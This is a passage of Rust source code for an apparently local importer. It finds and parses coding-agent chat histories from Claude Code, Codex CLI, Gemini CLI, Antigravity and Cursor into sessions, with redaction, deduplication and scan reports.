        if let Some(conv_id) = path
            .parent()
            .and_then(|p| p.parent())
            .and_then(|p| p.parent())
            .and_then(|p| p.file_name())
            .and_then(|s| s.to_str())
        {
            session_id = conv_id.to_string();
        }
    }

    let mut folder = default_folder.to_string();
    let mut working_dir: Option<String> = None;
    let mut turns = Vec::new();
    let mut touched_files = BTreeSet::new();
    let mut subagent_count = 0usize;
    let mut bad_lines = 0usize;
    let mut meta_id_seen = false;
    let mut session_start: Option<String> = None;

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(val) = serde_json::from_str::<Value>(line) else {
            bad_lines += 1;
            continue;
        };

        // Support OpenAI Codex CLI `session_meta` & `response_item` JSONL envelope
        let inner = val.get("payload").unwrap_or(&val);

        let is_meta = val.get("type").and_then(Value::as_str) == Some("session_meta");
        if is_meta {
            if let Some(sid) = inner
                .get("id")
                .or_else(|| val.get("sessionId"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                session_id = sid.to_string();
                meta_id_seen = true;
            }
        } else if !meta_id_seen
            && val.get("type").is_none()
            && val.get("role").is_none()
            && val.get("record_type").is_none()
        {
            // Older Codex rollouts open with a bare `{"id": "...", "timestamp": "..."}` line:
            // that id (not the date-based file name) identifies the session.
            if let Some(sid) = val
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty() && is_safe_resume_id(s))
            {
                session_id = sid.to_string();
                meta_id_seen = true;
            }
        }
        if session_start.is_none() {
            session_start = val
                .get("timestamp")
                .or_else(|| inner.get("timestamp"))
                .and_then(Value::as_str)
                .map(ToString::to_string);
        }

        if let Some(cwd) = inner
            .get("cwd")
            .or_else(|| val.get("cwd"))
            .or_else(|| val.get("workspace"))
            .and_then(Value::as_str)
        {
            if !cwd.is_empty() {
                working_dir = Some(cwd.to_string());
                if let Some(base) = last_path_segment(cwd) {
                    folder = base;
                }
            }
        }

        let role = inner
            .get("role")
            .or_else(|| val.get("role"))
            .or_else(|| val.get("author"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let mapped_role = match role {
            "user" | "human" => Some("user"),
            "assistant" | "model" | "agent" => Some("assistant"),
            _ => None,
        };

        if let Some(r) = mapped_role {
            let mut text = inner
                .get("content")
                .or_else(|| val.get("content"))
                .or_else(|| val.get("text"))
                .and_then(Value::as_str)
                .map(redact_sensitive_text)
                .unwrap_or_default();

            if text.is_empty() {
                if let Some(arr) = inner
                    .get("content")
                    .or_else(|| val.get("parts"))
                    .or_else(|| val.get("content"))
                    .and_then(Value::as_array)
                {
                    let collected: Vec<String> = arr
                        .iter()
                        .filter_map(|p| p.get("text").and_then(Value::as_str))
                        .map(redact_sensitive_text)
                        .collect();
                    text = collected.join("\n");
                }
            }

            let mut tool_actions = Vec::new();
            if let Some(tool) = val.get("tool_name").and_then(Value::as_str) {
                if tool == "invoke_subagent" {
                    subagent_count += 1;
                }
                tool_actions.push(tool.to_string());
            }
            if let Some(fp) = val.get("target_file").and_then(Value::as_str) {
                touched_files.insert(fp.to_string());
            }

            let cleaned = text.trim();
            if !cleaned.is_empty() && !is_codex_boilerplate(cleaned) {
                turns.push(ImportedTurn {
                    role: r.to_string(),
                    content: cleaned.to_string(),
                    model_hint: inner
                        .get("model")
                        .or_else(|| val.get("model"))
                        .and_then(Value::as_str)
                        .map(ToString::to_string),
                    tool_actions,
                    timestamp: val
                        .get("timestamp")
                        .and_then(Value::as_str)
                        .map(ToString::to_string)
                        // Old rollouts carry no per-line time: use the session start, not "now".
                        .or_else(|| session_start.clone()),
                    key: None,
                });
            }
        }
    }

    if turns.is_empty() {
        return Ok(None);
    }
    if matches!(
        source,
        ExternalAgentSource::CodexCli | ExternalAgentSource::GeminiCli
    ) && turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| t.content.starts_with(MIRK_CONTEXT_PROMPT_MARKER))
    {
        return Ok(None);
    }

    let title = turns
        .iter()
        .find(|t| t.role == "user")
        .map(|t| title_from_text(&t.content))
        .filter(|t| !t.is_empty())
        .unwrap_or_else(|| format!("{} session", source.display_name()));

    // The id comes from the (untrusted) transcript: only embed it into a copy-paste command
    // when it cannot carry shell metacharacters.
    let resume_cmd = match source {
        _ if !is_safe_resume_id(&session_id) => None,
        ExternalAgentSource::CodexCli => Some(format!("codex resume {session_id}")),
        ExternalAgentSource::ClaudeCode => Some(format!("claude --resume {session_id}")),
        _ => None,
    };

    Ok(Some(ImportedAgentSession {
        source,
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
    }))
}

fn parse_gemini_cli_json_file(path: &Path) -> Option<ImportedAgentSession> {
    let raw = read_transcript_lossy(path).ok()?;
    let val: Value = serde_json::from_str(&raw).ok()?;
    let msgs = val.get("messages")?.as_array()?;
    let session_start = val
        .get("startTime")
        .and_then(Value::as_str)
        .map(ToString::to_string);
    let mut turns = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    for m in msgs {
        let kind = m
            .get("type")
            .or_else(|| m.get("role"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let role = match kind {
            "user" | "human" => "user",
            "gemini" | "assistant" | "model" => "assistant",
            _ => continue,
        };
        let content = m
            .get("content")
            .and_then(|c| {
                c.as_str().map(ToString::to_string).or_else(|| {
                    c.as_array().map(|arr| {
                        arr.iter()
                            .filter_map(|p| p.get("text").and_then(Value::as_str))
                            .collect::<Vec<_>>()
                            .join("\n")
                    })
                })
            })
            .unwrap_or_default();
        let mut tool_actions: Vec<String> = m
            .get("toolCalls")
            .and_then(Value::as_array)
            .map(|calls| {
                calls
                    .iter()
                    .filter_map(|c| c.get("name").and_then(Value::as_str))
                    .map(ToString::to_string)
                    .collect()
            })
            .unwrap_or_default();
        if content.trim().is_empty() {
            // Tool-only model message: fold the tool names into the next answer.
            pending_tools.append(&mut tool_actions);
            continue;
        }
        if role == "assistant" {
            let mut all = std::mem::take(&mut pending_tools);
            all.append(&mut tool_actions);
            tool_actions = dedup_keep_order(all);
        } else {
            pending_tools.clear();
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(content.trim()),
            model_hint: m
                .get("model")
                .and_then(Value::as_str)
                .map(ToString::to_string),
            tool_actions,
            timestamp: m
                .get("timestamp")
                .and_then(Value::as_str)
                .map(ToString::to_string)
                .or_else(|| session_start.clone()),
            key: m
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("gm:{id}")),
        });
    }
    if turns.is_empty() {
        return None;
    }
    if turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| t.content.starts_with(MIRK_CONTEXT_PROMPT_MARKER))
    {
        return None;
    }
    let session_id = val
        .get("sessionId")
        .and_then(Value::as_str)
        .map(ToString::to_string)
        .or_else(|| {
            path.file_stem()
                .and_then(|s| s.to_str())
                .map(ToString::to_string)
        })
        .unwrap_or_else(|| "gemini-session".to_string());
    let title = turns
        .iter()
        .find(|t| t.role == "user")
        .map(|t| title_from_text(&t.content))
        .filter(|t| !t.is_empty())
        .unwrap_or_else(|| "Gemini CLI session".to_string());
    Some(ImportedAgentSession {
        source: ExternalAgentSource::GeminiCli,
        external_session_id: session_id,
        folder: GEMINI_FOLDER.to_string(),
        working_dir: None,
        title,
        resume_cmd: None,
        subagent_count: 0,
        touched_files: Vec::new(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines: 0,
    })
}

/// Project folder of Gemini CLI sessions: the transcript only carries an opaque `projectHash`
/// (mapping it to a directory is not verified), so they share one folder.
const GEMINI_FOLDER: &str = "Gemini CLI";

/// Counters describing one scan, so the UI can say what was (not) imported instead of silently
/// dropping files.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct ScanReport {
    /// Transcript files considered after filtering sub-agent / duplicate files.
    pub scanned_files: usize,
    /// Sub-agent and `transcript_full` files that were filtered out (not conversations).
    pub skipped_subagent_files: usize,
    /// Files that could not be read or contained no conversation.
    pub unreadable_or_empty_files: usize,
    /// Malformed JSON lines skipped inside parsed transcripts.
    pub bad_lines: usize,
    /// Files left out because of the per-root limit (the OLDEST ones, by modification time).
    pub truncated_by_limit: usize,
    /// Where each history source was looked for and what was found there.
    #[serde(default)]
    pub sources: Vec<SourceScan>,
}

/// One history location checked during a scan (shown in the Sync panel).
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct SourceScan {
    /// `claude_code`, `codex_cli`, ...
    pub source: String,
    /// Human name ("Claude Code").
    pub label: String,
    /// The folder that was checked.
    pub path: String,
    /// The folder exists.
    pub found: bool,
    /// Conversations read from it in this scan.
    pub sessions: usize,
}

impl ScanReport {
    pub fn merge(&mut self, other: &ScanReport) {
        self.scanned_files += other.scanned_files;
        self.skipped_subagent_files += other.skipped_subagent_files;
        self.unreadable_or_empty_files += other.unreadable_or_empty_files;
        self.bad_lines += other.bad_lines;
        self.truncated_by_limit += other.truncated_by_limit;
        self.sources.extend(other.sources.iter().cloned());
    }

    /// Records one checked location; repeated locations of a source are summed.
    pub fn note_source(
        &mut self,
        src: ExternalAgentSource,
        path: &Path,
        found: bool,
        sessions: usize,
    ) {
        let path = path.to_string_lossy().to_string();
        if let Some(e) = self
            .sources
            .iter_mut()
            .find(|e| e.source == src.as_str() && e.path == path)
        {
            e.found |= found;
            e.sessions += sessions;
            return;
        }
        self.sources.push(SourceScan {
            source: src.as_str().to_string(),
            label: src.display_name().to_string(),
            path,
            found,
            sessions,
        });
    }
}

/// Default cap of transcript files per scanned root (newest first). Override with
/// `MIRK_IMPORT_MAX_FILES`.
pub const DEFAULT_MAX_FILES_PER_ROOT: usize = 2000;

fn max_files_per_root() -> usize {
    std::env::var("MIRK_IMPORT_MAX_FILES")
        .ok()
        .and_then(|v| v.trim().parse::<usize>().ok())
        .filter(|n| *n > 0)
        .unwrap_or(DEFAULT_MAX_FILES_PER_ROOT)
}

fn file_mtime(path: &Path) -> std::time::SystemTime {
    std::fs::metadata(path)
        .and_then(|m| m.modified())
        .unwrap_or(std::time::UNIX_EPOCH)
}

/// Newest first; ties broken by path so the order is deterministic.
fn sort_newest_first(files: &mut [(PathBuf, std::time::SystemTime)]) {
    files.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
}

fn mtime_rfc3339(t: std::time::SystemTime) -> Option<String> {
    (t != std::time::UNIX_EPOCH).then(|| chrono::DateTime::<chrono::Utc>::from(t).to_rfc3339())
}

/// Normalises a transcript timestamp to UTC RFC 3339 (lexicographically sortable); `None` when it
/// does not parse.
pub fn normalize_timestamp(ts: &str) -> Option<String> {
    chrono::DateTime::parse_from_rfc3339(ts.trim())
        .ok()
        .map(|d| d.with_timezone(&chrono::Utc).to_rfc3339())
}

impl ImportedAgentSession {
    /// Collision-free thread id: derived from the FULL source + session id (never a truncated
    /// prefix, which made distinct sessions with a common prefix overwrite each other).
    pub fn stable_thread_id(&self) -> String {
        let digest = sha2::Sha256::digest(
            format!("{}:{}", self.source.as_str(), self.external_session_id).as_bytes(),
        );
        format!("th-ext-{}", &hex::encode(digest)[..24])
    }

    /// Gives every turn without a source key a content-derived one (`h:<hash>:<n>`, `n` counting
    /// identical turns), so re-importing the same transcript never duplicates messages.
    pub fn assign_missing_keys(&mut self) {
        let mut seen: HashMap<String, usize> = HashMap::new();
        for t in &mut self.turns {
            if t.key.is_none() {
                let h = hex::encode(sha2::Sha256::digest(
                    format!("{}\n{}", t.role, t.content).as_bytes(),
                ));
                let n = seen.entry(h.clone()).or_insert(0);
                t.key = Some(format!("h:{}:{n}", &h[..20]));
                *n += 1;
            }
        }
    }

    /// Fills turns lacking a timestamp (Gemini/Cursor/old Codex files) with the file's
    /// modification time, so a session sorts by when it was last active rather than imported.
    fn fill_missing_timestamps(&mut self, fallback: Option<&str>) {
        let Some(fb) = fallback else { return };
        for t in &mut self.turns {
            if t.timestamp
                .as_deref()
                .and_then(normalize_timestamp)
                .is_none()
            {
                t.timestamp = Some(fb.to_string());
            }
        }
    }
}

/// Scans a directory root for `.jsonl` transcripts from Claude Code, Codex CLI, Gemini CLI, or Antigravity.
pub fn scan_external_transcript_directory(
    root: &Path,
    source_hint: ExternalAgentSource,
) -> Vec<ImportedAgentSession> {
    scan_external_transcript_directory_with_report(root, source_hint, max_files_per_root()).0
}

/// Like [`scan_external_transcript_directory`] with an explicit file limit and a report. Sub-agent
/// files are filtered out FIRST, then the files are sorted by modification time (newest first) and
/// only then is the limit applied, so the most recent conversations are never the ones dropped.
pub fn scan_external_transcript_directory_with_report(
    root: &Path,
    source_hint: ExternalAgentSource,
    max_files: usize,
) -> (Vec<ImportedAgentSession>, ScanReport) {
    let mut report = ScanReport::default();
    let mut all = Vec::new();
    collect_jsonl_files(root, 0, 5, &mut all);

    let default_folder = match source_hint {
        ExternalAgentSource::Antigravity => "antigravity-workspace",
        ExternalAgentSource::CodexCli => "codex-workspace",
        ExternalAgentSource::GeminiCli => "gemini-workspace",
        ExternalAgentSource::CursorIde => "cursor-workspace",
        _ => "imported-workspace",
    };

    let mut files: Vec<(PathBuf, std::time::SystemTime)> = Vec::new();
    for file in all {
        let is_subagent = file
            .components()
            .any(|c| c.as_os_str().to_str() == Some("subagents"));
        let is_full_dump = file
            .file_name()
            .and_then(|s| s.to_str())
            .map(|n| n == "transcript_full.jsonl")
            .unwrap_or(false);
        if is_subagent || is_full_dump {
            report.skipped_subagent_files += 1;
            continue;
        }
        let mtime = file_mtime(&file);
        files.push((file, mtime));
    }
    sort_newest_first(&mut files);
    if files.len() > max_files {
        report.truncated_by_limit = files.len() - max_files;
        files.truncate(max_files);
    }
    report.scanned_files = files.len();

    let mut sessions = Vec::new();
    for (file, mtime) in files {
        let parsed = match source_hint {
            ExternalAgentSource::ClaudeCode => parse_claude_code_jsonl_file(&file).ok().flatten(),
            other => parse_generic_agent_jsonl_file(&file, other, default_folder)
                .ok()
                .flatten(),
        };
        match parsed {
            Some(mut sess) => {
                report.bad_lines += sess.bad_lines;
                sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                sessions.push(sess);
            }
            None => report.unreadable_or_empty_files += 1,
        }
    }
    (sessions, report)
}

fn collect_json_chat_files(dir: &Path, depth: usize, max_depth: usize, out: &mut Vec<PathBuf>) {
    if depth > max_depth || !dir.exists() {
        return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.filter_map(|e| e.ok()) {
        let p = entry.path();
        if p.is_dir() {
            collect_json_chat_files(&p, depth + 1, max_depth, out);
        } else if p.extension().and_then(|x| x.to_str()) == Some("json") {
            if let Some(name) = p.file_name().and_then(|s| s.to_str()) {
                if name.starts_with("session-") || name.contains("chat") {
                    out.push(p);
                }
            }
        }
    }
}

/// Automatically discovers local coding agent chat histories on the developer's machine
/// (macOS, Windows, Linux) across Claude Code, Codex CLI, Gemini CLI, Antigravity, and Cursor IDE.
pub fn discover_default_local_agent_sessions() -> Vec<ImportedAgentSession> {
    discover_default_local_agent_sessions_with_report().0
}

/// Like [`discover_default_local_agent_sessions`], also returning the scan report.
pub fn discover_default_local_agent_sessions_with_report() -> (Vec<ImportedAgentSession>, ScanReport)
{
    let mut discovered = Vec::new();
    let mut report = ScanReport::default();
    let max_files = max_files_per_root();
    let home = std::env::var_os("USERPROFILE")
        .or_else(|| std::env::var_os("HOME"))
        .map(PathBuf::from);

    let Some(home_dir) = home else {
        return (discovered, report);
    };
    let mut scan = |dir: &Path, src: ExternalAgentSource, report: &mut ScanReport| {
        let (sessions, rep) = scan_external_transcript_directory_with_report(dir, src, max_files);
        report.merge(&rep);
        report.note_source(src, dir, true, sessions.len());
        discovered.extend(sessions);
    };

    // 1. Claude Code (`$CLAUDE_CONFIG_DIR/projects` or `~/.claude/projects`)
    let claude_projects = std::env::var_os("CLAUDE_CONFIG_DIR")
        .map(|d| PathBuf::from(d).join("projects"))
        .unwrap_or_else(|| home_dir.join(".claude").join("projects"));
    if claude_projects.is_dir() {
        scan(
            &claude_projects,
            ExternalAgentSource::ClaudeCode,
            &mut report,
        );
    } else {
        report.note_source(ExternalAgentSource::ClaudeCode, &claude_projects, false, 0);
    }

    // 2. OpenAI Codex CLI (`$CODEX_HOME/sessions` + `archived_sessions`)
    let codex_base = std::env::var_os("CODEX_HOME")
        .map(PathBuf::from)
        .unwrap_or_else(|| home_dir.join(".codex"));
    let mut codex_seen = false;
    for sub in ["sessions", "archived_sessions"] {
        let dir = codex_base.join(sub);
        if dir.is_dir() {
            codex_seen = true;
            scan(&dir, ExternalAgentSource::CodexCli, &mut report);
        }
    }
    if !codex_seen {
        report.note_source(
            ExternalAgentSource::CodexCli,
            &codex_base.join("sessions"),
            false,
            0,
        );
    }

    // 3. Gemini CLI & Local Antigravity (skip cloud sandbox's own active runtime folder)
    let mut gemini_json: Vec<(PathBuf, std::time::SystemTime)> = Vec::new();
    if !Path::new("/opt/antigravity/tokens").exists() {
        let gemini_tmp = home_dir.join(".gemini").join("tmp");
        if !gemini_tmp.is_dir() {
            report.note_source(ExternalAgentSource::GeminiCli, &gemini_tmp, false, 0);
        }
        if gemini_tmp.is_dir() {
            scan(&gemini_tmp, ExternalAgentSource::GeminiCli, &mut report);
            let mut json_chats = Vec::new();
            collect_json_chat_files(&gemini_tmp, 0, 4, &mut json_chats);
            gemini_json = json_chats
                .into_iter()
                .map(|p| {
                    let m = file_mtime(&p);
                    (p, m)
                })
                .collect();
        }
        for ag_dir in [
            home_dir.join(".gemini").join("antigravity").join("brain"),
            home_dir.join(".gemini").join("jetski").join("brain"),
        ] {
            if ag_dir.is_dir() {
                scan(&ag_dir, ExternalAgentSource::Antigravity, &mut report);
            }
        }
    }
    sort_newest_first(&mut gemini_json);
    if gemini_json.len() > max_files {
        report.truncated_by_limit += gemini_json.len() - max_files;
        gemini_json.truncate(max_files);
    }
    let gemini_tmp_dir = home_dir.join(".gemini").join("tmp");
    for (jf, mtime) in gemini_json {
        report.scanned_files += 1;
        match parse_gemini_cli_json_file(&jf) {
            Some(mut sess) => {
                sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                discovered.push(sess);
                report.note_source(ExternalAgentSource::GeminiCli, &gemini_tmp_dir, true, 1);
            }
            None => report.unreadable_or_empty_files += 1,
        }
    }

    // 4. Antigravity Desktop & Cursor IDE read-only SQLite `state.vscdb`
    let appdata = std::env::var_os("APPDATA").map(PathBuf::from);
    let ide_roots = [
        (
            home_dir.join("Library/Application Support/Antigravity/User/workspaceStorage"),
            ExternalAgentSource::Antigravity,
        ),
        (
            home_dir.join(".config/Antigravity/User/workspaceStorage"),
            ExternalAgentSource::Antigravity,
        ),
        (
            appdata
                .as_ref()
                .map(|a| a.join("Antigravity/User/workspaceStorage"))
                .unwrap_or_default(),
            ExternalAgentSource::Antigravity,
        ),
        (
            home_dir.join("Library/Application Support/Cursor/User/workspaceStorage"),
            ExternalAgentSource::CursorIde,
        ),
        (
            home_dir.join(".config/Cursor/User/workspaceStorage"),
            ExternalAgentSource::CursorIde,
        ),
        (
            appdata
                .as_ref()
                .map(|a| a.join("Cursor/User/workspaceStorage"))
                .unwrap_or_default(),
            ExternalAgentSource::CursorIde,
        ),
    ];

    let mut ide_seen: Vec<ExternalAgentSource> = Vec::new();
    for (ws_root, src) in ide_roots {
        if ws_root.as_os_str().is_empty() || !ws_root.is_dir() {
            continue;
        }
        ide_seen.push(src);
        let Ok(entries) = std::fs::read_dir(&ws_root) else {
            continue;
        };
        let mut dbs: Vec<(PathBuf, std::time::SystemTime)> = entries
            .filter_map(|e| e.ok())
            .map(|e| e.path().join("state.vscdb"))
            .filter(|p| p.is_file())
            .map(|p| {
                let m = file_mtime(&p);
                (p, m)
            })
            .collect();
        sort_newest_first(&mut dbs);
        if dbs.len() > max_files {
            report.truncated_by_limit += dbs.len() - max_files;
            dbs.truncate(max_files);
        }
        for (vscdb, mtime) in dbs {
            report.scanned_files += 1;
            let found = parse_ide_vscdb_sessions(&vscdb, src);
            if found.is_empty() {
                report.unreadable_or_empty_files += 1;
            }
            report.note_source(src, &ws_root, true, found.len());
            for mut sess in found {
                sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                discovered.push(sess);
            }
        }
        report.note_source(src, &ws_root, true, 0);
    }
    for src in [
        ExternalAgentSource::Antigravity,
        ExternalAgentSource::CursorIde,
    ] {
        if !ide_seen.contains(&src) && !report.sources.iter().any(|e| e.source == src.as_str()) {
            let hint = match src {
                ExternalAgentSource::Antigravity => "Antigravity/User/workspaceStorage",
                _ => "Cursor/User/workspaceStorage",
            };
            report.note_source(src, Path::new(hint), false, 0);
        }
    }

    (discovered, report)
}

/// Reads Cursor IDE's local `state.vscdb` in strict `SQLITE_OPEN_READ_ONLY` mode to extract recent Composer prompts.
pub fn parse_cursor_vscdb_readonly(vscdb_path: &Path) -> Option<ImportedAgentSession> {
    parse_ide_vscdb_readonly(vscdb_path, ExternalAgentSource::CursorIde)
}

/// First conversation of [`parse_ide_vscdb_sessions`] (kept for API compatibility).
pub fn parse_ide_vscdb_readonly(
    vscdb_path: &Path,
    source: ExternalAgentSource,
) -> Option<ImportedAgentSession> {
    parse_ide_vscdb_sessions(vscdb_path, source)
        .into_iter()
        .next()
}

fn vscdb_item(conn: &rusqlite::Connection, key: &str) -> Option<Value> {
    use rusqlite::types::Value as SqlValue;
    let raw: SqlValue = conn
        .query_row("SELECT value FROM ItemTable WHERE key = ?1", [key], |r| {
            r.get(0)
        })
        .ok()?;
    let text = match raw {
        SqlValue::Text(t) => t,
        SqlValue::Blob(b) => String::from_utf8_lossy(&b).into_owned(),
        _ => return None,
    };
    serde_json::from_str(&text).ok()
}

/// Extracts the conversations stored in an IDE workspace `state.vscdb`.
///
/// NOT verified against real Cursor / Antigravity files (none available while this was written);
/// it is defensive about shape. Handled:
/// * `aiService.prompts` / `jetskiStateSync.agentManagerInitState`: array of `{text}` ->
///   user-only turns (these keys hold prompts, the assistant's replies are not stored there).
/// * `workbench.panel.aichat.view.aichat.chatdata`: `{tabs:[{tabId, chatTitle, bubbles:[{type,
///   text|rawText}]}]}` -> one conversation per tab with both roles (the layout older Cursor
///   builds used; newer builds keep composer chats in `cursorDiskKV`, which is NOT read).
pub fn parse_ide_vscdb_sessions(
    vscdb_path: &Path,
    source: ExternalAgentSource,
) -> Vec<ImportedAgentSession> {
    let Ok(conn) = rusqlite::Connection::open_with_flags(
        vscdb_path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    ) else {
        return Vec::new();
    };

    // Attempt to read sibling `workspace.json` to get the real project folder name & path
    let mut folder = format!("{}-workspace", source.as_str().trim_end_matches("_ide"));
    let mut working_dir = None;
    if let Some(ws_dir) = vscdb_path.parent() {
        let ws_json = ws_dir.join("workspace.json");
        if let Ok(raw_ws) = std::fs::read_to_string(ws_json) {
            if let Ok(ws_val) = serde_json::from_str::<Value>(&raw_ws) {
                if let Some(uri) = ws_val.get("folder").and_then(Value::as_str) {
                    let clean = file_uri_to_path(uri);
                    working_dir = Some(clean.clone());
                    if let Some(seg) = last_path_segment(&clean) {
                        folder = seg;
                    }
                }
            }
        }
    }
    let ws_hash = vscdb_path
        .parent()
        .and_then(|p| p.file_name())
        .and_then(|s| s.to_str())
        .unwrap_or("ide-ws");
    let short_id: String = ws_hash.chars().take(12).collect();
    let prefix = if source == ExternalAgentSource::Antigravity {
        "ag"
    } else {
        "cur"
    };
    let make = |id: String, title: Option<String>, turns: Vec<ImportedTurn>| {
        let title = title
            .filter(|t| !t.trim().is_empty())
            .or_else(|| {
                turns
                    .iter()
                    .find(|t| t.role == "user")
                    .map(|t| title_from_text(&t.content))
            })
            .unwrap_or_else(|| format!("{} chat", source.display_name()));
        ImportedAgentSession {
            source,
            external_session_id: id,
            folder: folder.clone(),
            working_dir: working_dir.clone(),
            title,
            resume_cmd: None,
            subagent_count: 0,
            touched_files: Vec::new(),
            turns,
            transcript_path: vscdb_path.to_string_lossy().to_string(),
            bad_lines: 0,
        }
    };

    let mut out = Vec::new();

    // Prompt lists (user-only).
    let mut prompt_turns = Vec::new();
    for key in ["aiService.prompts", "jetskiStateSync.agentManagerInitState"] {
        if let Some(arr) = vscdb_item(&conn, key).and_then(|v| v.as_array().cloned()) {
            for item in &arr {
                if let Some(txt) = item.get("text").and_then(Value::as_str) {
                    if !txt.trim().is_empty() {
                        prompt_turns.push(ImportedTurn {
                            role: "user".to_string(),
                            content: redact_sensitive_text(txt.trim()),
                            model_hint: Some(source.display_name().to_string()),
                            tool_actions: Vec::new(),
                            timestamp: None,
                            key: None,
                        });
                    }
                }
            }
        }
    }
    if !prompt_turns.is_empty() {
        out.push(make(format!("{prefix}-{short_id}"), None, prompt_turns));
    }

    // Chat tabs with bubbles (both roles).
    if let Some(tabs) = vscdb_item(&conn, "workbench.panel.aichat.view.aichat.chatdata")
        .and_then(|v| v.get("tabs").and_then(Value::as_array).cloned())
    {
        for (i, tab) in tabs.iter().enumerate() {
            let mut turns = Vec::new();
            for b in tab
                .get("bubbles")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                let role = match b.get("type").and_then(Value::as_str) {
                    Some("user") => "user",
                    Some("ai" | "assistant" | "bot") => "assistant",
                    _ => continue,
                };
                let text = b
                    .get("text")
                    .or_else(|| b.get("rawText"))
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .trim();
                if text.is_empty() {
                    continue;
                }
                turns.push(ImportedTurn {
                    role: role.to_string(),
                    content: redact_sensitive_text(text),
                    model_hint: Some(source.display_name().to_string()),
                    tool_actions: Vec::new(),
                    timestamp: None,
                    key: b
                        .get("id")
                        .and_then(Value::as_str)
                        .filter(|s| !s.is_empty())
                        .map(|id| format!("ide:{id}")),
                });
            }
            if turns.is_empty() {
                continue;
            }
            let tab_id: String = tab
                .get("tabId")
                .and_then(Value::as_str)
                .map(|s| s.chars().filter(|c| c.is_alphanumeric()).take(12).collect())
                .filter(|s: &String| !s.is_empty())
                .unwrap_or_else(|| format!("tab{i}"));
            let title = tab
                .get("chatTitle")
                .and_then(Value::as_str)
                .map(|t| t.chars().take(60).collect::<String>());
            out.push(make(format!("{prefix}-{short_id}-{tab_id}"), title, turns));
        }
    }
    out
}

/// Parses an uploaded `.jsonl` or `.json` chat export; returns the FIRST conversation (see
/// [`parse_raw_transcript_payload_all`] for files holding several).
pub fn parse_raw_transcript_payload(
    filename: &str,
    content: &str,
    folder_override: Option<&str>,
    source_override: Option<ExternalAgentSource>,
) -> Option<ImportedAgentSession> {
    parse_raw_transcript_payload_all(filename, content, folder_override, source_override)
        .into_iter()
        .next()
}

fn raw_message_text(m: &Value) -> String {
    match m.get("text").or_else(|| m.get("content")) {
        Some(Value::String(s)) => s.clone(),
        Some(Value::Array(blocks)) => blocks
            .iter()
            .filter(|b| {
                matches!(
                    b.get("type").and_then(Value::as_str),
                    None | Some("text" | "output_text" | "input_text")
                )
            })
            .filter_map(|b| b.get("text").and_then(Value::as_str))
            .collect::<Vec<_>>()
            .join("\n"),
        _ => String::new(),
    }
}

fn raw_conversation_to_session(
    conv: &Value,
    filename: &str,
    source: ExternalAgentSource,
    folder: &str,
) -> Option<ImportedAgentSession> {
    let msgs = conv
        .get("chat_messages")
        .or_else(|| conv.get("messages"))
        .and_then(Value::as_array)?;
    let mut turns = Vec::new();
    for m in msgs {
        let sender = m
            .get("sender")
            .or_else(|| m.get("role"))
            .and_then(Value::as_str)
            .unwrap_or("user");
        // `system` / `tool` / `function` rows are plumbing, not assistant speech.
        let role = match sender {
            "human" | "user" => "user",
            "assistant" | "ai" | "model" | "gemini" => "assistant",
            _ => continue,
        };
        let txt = raw_message_text(m);
        if txt.trim().is_empty() {
            continue;
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(txt.trim()),
            model_hint: Some(source.display_name().to_string()),
            tool_actions: Vec::new(),
            timestamp: m
                .get("created_at")
                .or_else(|| m.get("timestamp"))
                .and_then(Value::as_str)
                .map(ToString::to_string),
            key: m
                .get("uuid")
                .or_else(|| m.get("id"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("raw:{id}")),
        });
    }
    if turns.is_empty() {
        return None;
    }
    let title = conv
        .get("name")
        .or_else(|| conv.get("title"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.chars().take(60).collect())
        .unwrap_or_else(|| title_from_text(&turns[0].content));
    let clean_stem: String = filename
        .chars()
        .filter(|c| c.is_alphanumeric() || *c == '-')
        .take(14)
        .collect();
    // A stable id from the conversation's own identity keeps a re-upload of the same chat an
    // update. Without one, the id embeds a digest of the conversation's first turns (not of the
    // whole content, which changes when the chat grows).
    let native_id: Option<String> = ["uuid", "id", "conversation_id", "sessionId"]
        .iter()
        .find_map(|k| conv.get(*k).and_then(Value::as_str))
        .map(|s| {
            s.chars()
                .filter(|c| c.is_alphanumeric() || *c == '-')
                .take(64)
                .collect()
        })
        .filter(|s: &String| !s.is_empty());
    let external_session_id = match native_id {
        Some(id) => format!("imp-{id}"),
        None => {
            let seed: String = turns
                .iter()
                .take(3)
                .map(|t| format!("{}\n{}\n", t.role, t.content))
                .collect();
            format!(
                "imp-{clean_stem}-{}",
                &hex::encode(sha2::Sha256::digest(seed.as_bytes()))[..16]
            )
        }
    };
    Some(ImportedAgentSession {
        source,
        external_session_id,
        folder: folder.to_string(),
        working_dir: None,
        title,
        resume_cmd: None,
        subagent_count: 0,
        touched_files: Vec::new(),
        turns,
        transcript_path: filename.to_string(),
        bad_lines: 0,
